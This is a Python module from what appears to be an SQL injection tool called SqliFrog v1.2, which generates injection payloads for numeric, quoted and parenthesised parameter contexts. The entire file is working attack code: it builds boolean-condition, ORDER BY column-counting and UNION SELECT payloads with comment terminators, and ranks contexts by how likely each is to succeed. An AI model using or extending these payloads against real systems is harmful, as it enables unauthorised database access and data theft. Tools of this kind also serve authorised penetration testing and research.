# SqliFrog v1.2 — injection contexts.
# v1.1 assumed every parameter lived in a single-quoted string (' AND ...).
# Real parameters also live in numeric, double-quoted and parenthesised
# contexts; each context knows how to wrap a condition / ORDER BY / UNION
# around the parameter's original value.
from dataclasses import dataclass


@dataclass(frozen=True)
class InjectionContext:
    name: str

    def condition(self, original: str, cond: str) -> str:
        """Payload that is true/false with `cond`, preserving original value."""
        o = original or ""
        if self.name == "numeric":
            return f"{o or '1'} AND ({cond})"
        if self.name == "single_quote":
            return f"{o}' AND ({cond})-- -"
        if self.name == "double_quote":
            return f'{o}" AND ({cond})-- -'
        if self.name == "paren_single":
            return f"{o}') AND ({cond})-- -"
        if self.name == "paren_numeric":
            return f"{o or '1'}) AND ({cond})-- -"
        raise ValueError(self.name)

    def order_by(self, original: str, n: int) -> str:
        o = original or ""
        if self.name == "numeric":
            return f"{o or '1'} ORDER BY {n}-- -"
        if self.name == "single_quote":
            return f"{o}' ORDER BY {n}-- -"
        if self.name == "double_quote":
            return f'{o}" ORDER BY {n}-- -'
        if self.name == "paren_single":
            return f"{o}') ORDER BY {n}-- -"
        if self.name == "paren_numeric":
            return f"{o or '1'}) ORDER BY {n}-- -"
        raise ValueError(self.name)

    def union_select(self, original: str, columns: str) -> str:
        # -1 makes the original SELECT return no row so UNION rows show.
        if self.name == "numeric":
            return f"-1 UNION SELECT {columns}-- -"
        if self.name == "single_quote":
            return f"-1' UNION SELECT {columns}-- -"
        if self.name == "double_quote":
            return f'-1" UNION SELECT {columns}-- -'
        if self.name == "paren_single":
            return f"-1') UNION SELECT {columns}-- -"
        if self.name == "paren_numeric":
            return f"-1) UNION SELECT {columns}-- -"
        raise ValueError(self.name)


def contexts_for(original: str):
    """Most-likely context first, based on the original value's shape."""
    value = (original or "").strip()
    numeric = value.replace(".", "", 1).lstrip("-").isdigit()
    order = (["numeric", "paren_numeric", "single_quote", "double_quote", "paren_single"]
             if numeric else
             ["single_quote", "double_quote", "paren_single", "numeric", "paren_numeric"])
    return [InjectionContext(name) for name in order]
